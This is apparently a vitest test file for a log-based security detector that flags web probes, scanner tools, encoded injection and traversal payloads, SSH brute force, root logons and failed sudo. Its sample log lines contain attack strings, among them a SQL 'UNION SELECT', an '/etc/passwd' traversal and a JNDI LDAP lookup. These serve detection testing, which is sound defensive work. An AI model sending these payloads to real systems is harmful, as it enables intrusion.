import { describe, expect, it } from "vitest";
import type { LogRecord } from "../dt/logs.js";
import { isInternalIp, logonFindings, logonHits, webFindings, webHits } from "./securitySignals.js";

const T = Date.parse("2026-12-26T09:00:00Z");
const record = (content: string, over: Partial<LogRecord> = {}): LogRecord => ({ at: T, content, host: "vm-1", hostId: "HOST-1", group: "", source: "proxy", process: "PGI-1", ...over });
// Lines as the cluster returned them.
const access = (ip: string, request: string, answer: string, agent = "Mozilla/5.0 (Windows NT 10.0) Chrome/126.0.0.0") => `${ip} - [26/Dec/2026:09:22:02 +0000] "${request}" ${answer} "-" "${agent}" `;
const web = (records: LogRecord[], hours = 6) => webFindings(webHits(records), hours, () => null);
const ssh = (lines: string[], over: Partial<LogRecord> = {}) => logonFindings(logonHits(lines.map((line) => record(line, over))), () => null);

describe("web signals", () => {
  it("takes nearly equal answers to unrelated paths for the default page", () => {
    const found = web([
      record(access("91.92.40.121", "GET /.git/HEAD HTTP/1.1", "200 898")), record(access("114.80.41.216", "GET /.git/config HTTP/1.1", "200 872")), record(access("114.80.41.216", "GET /.env HTTP/1.1", "200 870")),
    ]);
    expect(found.map(({ kind, severity, ips }) => [kind, severity, ips[0]!.name])).toEqual([["probe_path", "low", "91.92.40.121"], ["probe_path", "low", "114.80.41.216"]]);
    expect(found[0]!.why).toContain("기본 페이지");
  });

  it("does not let two copies of one file vouch for each other", () => {
    const [found] = web([record(access("8.8.8.8", "GET /.env HTTP/1.1", "200 512")), record(access("8.8.8.8", "GET /.env.bak HTTP/1.1", "200 512"))]);
    expect(found).toMatchObject({ severity: "medium", count: 2 });
    expect(found!.why).toContain("실제로 무엇이 내려갔는지");
  });

  it("lowers what was refused, redirected or answered without a body", () => {
    const why = (answer: string) => { const [found] = web([record(access("8.8.8.8", "GET /.env HTTP/1.1", answer))]); expect(found!.severity).toBe("low"); return found!.why; };
    expect(why("404 153")).toContain("거부되었습니다");
    expect(why("302 0")).toContain("리다이렉트");
    expect(why("200 -")).toContain("본문이 없었습니다");
  });

  it("counts a request that a proxy and the server behind it logged once, under the public address", () => {
    const behind = record(access("172.19.0.17", "GET /.env HTTP/1.0", "200 857"), { process: "PGI-2", source: "frontend", at: T + 1000 });
    expect(web([record(access("8.8.8.8", "GET /.env HTTP/1.1", "200 870")), behind]).map(({ count, ips }) => [count, ips[0]!.name])).toEqual([[1, "8.8.8.8"]]);
    // Alone, the inner line stays and says that the source is not known.
    expect(web([behind])[0]).toMatchObject({ external: false, count: 1, why: expect.stringContaining("앞단 프록시") });
  });

  it("takes the caller from a trailing X-Forwarded-For, never from the browser's version", () => {
    const line = '10.0.0.9 - - [26/Dec/2026:09:22:02 +0000] "GET /.env HTTP/1.1" 404 5 "-" "Chrome/126.0.0.0"';
    expect(web([record(`${line} "203.0.113.7, 10.0.0.3"`)])[0]!.ips[0]!.name).toBe("203.0.113.7");
    expect(web([record(line)])[0]!.ips[0]!.name).toBe("10.0.0.9");
  });

  it("finds tools and payloads, also encoded, and folds one subnet", () => {
    const found = web([
      record(access("8.8.8.8", "GET /?q=1%27+UNION+SELECT+1 HTTP/1.1", "500 5")), record(access("8.8.8.9", "GET /a/..%2f..%2fetc%2fpasswd HTTP/1.1", "500 5")),
      record(access("9.9.9.9", "GET / HTTP/1.1", "200 5000", "sqlmap/1.8")), record(access("7.7.7.7", "GET /portal HTTP/1.1", "404 0", "Mozilla/5.0 zgrab/0.x")),
    ]);
    expect(found.map(({ kind, severity, subject }) => [kind, severity, subject]).sort()).toEqual([["injection", "medium", "8.8.8.0/24 (2 IP)"], ["scanner_tool", "high", "9.9.9.9"], ["scanner_tool", "medium", "7.7.7.7"]]);
  });

  it("leaves application logs, ordinary requests and RUM beacons alone", () => {
    expect(web([
      record("[DEBUG]: Env var [MANAGER_PORT] has value [8080]"), record('{"thread":"http-nio-8080-exec-2","message":"git"}'), record(access("8.8.8.8", "GET /environment HTTP/1.1", "200 9")),
      record(access("8.8.8.8", "POST /rb_ea627a50?url=http%3A%2F%2Fx%2F..%2F.env HTTP/1.1", "200 9")),
    ])).toEqual([]);
  });

  it("reports denials from 50 on, by the hour", () => {
    const denied = (ip: string, n: number) => Array.from({ length: n }, (_, i) => record(access(ip, `GET /api/${i} HTTP/1.1`, "401 0")));
    expect(web(denied("8.8.8.8", 49))).toEqual([]);
    expect(web(denied("8.8.8.8", 300), 1)[0]).toMatchObject({ kind: "auth_denied", severity: "high", count: 300, accountCount: 0, pathCount: 300 });
    expect(web(denied("8.8.8.8", 300), 6)[0]!.severity).toBe("medium");
    expect(web(denied("10.0.0.8", 300), 1)[0]!.severity).toBe("low");
  });
});

describe("logon signals", () => {
  it("counts connections, whichever lines each left", () => {
    const [found, ...rest] = ssh([
      "Connection closed by invalid user christianna 2.57.121.112 port 35106 [preauth]", "Invalid user christianna from 2.57.121.112 port 35106",
      "Connection closed by authenticating user root 118.36.184.94 port 54764 [preauth]", "Invalid user  from 5.6.7.8 port 1", "Connection closed by invalid user  5.6.7.8 port 1 [preauth]",
      "error: maximum authentication attempts exceeded for root from 9.8.7.6 port 22 ssh2 [preauth]",
      // A port scan never tried to log on.
      "Connection closed by 185.242.226.17 port 48010 [preauth]",
    ]);
    expect(rest).toEqual([]);
    expect(found).toMatchObject({ kind: "ssh_fail", severity: "high", count: 4, external: true, ipCount: 4, subject: "외부 IP 4개", accounts: [{ name: "root", count: 2 }, { name: "christianna", count: 1 }] });
  });

  it("keeps the key while addresses change, and internal sources apart", () => {
    const key = (ip: string) => ssh([`Invalid user a from ${ip} port 1`])[0]!.key;
    expect(key("8.8.8.8")).toBe(key("9.9.9.9"));
    expect(key("10.0.0.1")).not.toBe(key("8.8.8.8"));
    expect(ssh(["Invalid user a from 10.0.0.1 port 1"])[0]!.severity).toBe("low");
  });

  it("does not count PAM's line on top of sshd's", () => {
    const pam = "pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=8.8.8.8  user=root";
    expect(ssh([pam, "Failed password for root from 8.8.8.8 port 40000 ssh2"])[0]!.count).toBe(1);
    expect(ssh([pam])[0]).toMatchObject({ count: 1, accounts: [{ name: "root", count: 1 }] });
  });

  it("finds root logons, refused sudo and attack strings", () => {
    const found = ssh([
      "Accepted publickey for root from 8.8.8.8 port 1 ssh2: RSA SHA256:x", "Accepted publickey for bob from 8.8.8.8 port 2 ssh2", "bob : user NOT in sudoers ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/sh",
      "Dec 26 vm-1 sudo[12]:   eve : 3 incorrect password attempts ; TTY=pts/0", "Invalid user ${jndi:ldap://x.nessus.org/a} from 7.7.7.7 port 5",
    ]);
    expect(found.map(({ kind, severity, subject }) => [kind, severity, subject]).sort()).toEqual([["auth_injection", "medium", "7.7.7.7"], ["root_login", "high", "root ← 8.8.8.8"], ["sudo_fail", "medium", "bob"], ["sudo_fail", "medium", "eve"]]);
  });
});

it("knows which addresses are internal", () => {
  expect(["10.1.2.3", "172.19.0.5", "192.168.0.1", "100.64.0.1", "::1", "fe80::1", "::ffff:10.0.0.1"].every(isInternalIp)).toBe(true);
  expect(["172.32.0.1", "8.8.8.8", "2001:db8::1", "::ffff:8.8.8.8"].some(isInternalIp)).toBe(false);
});
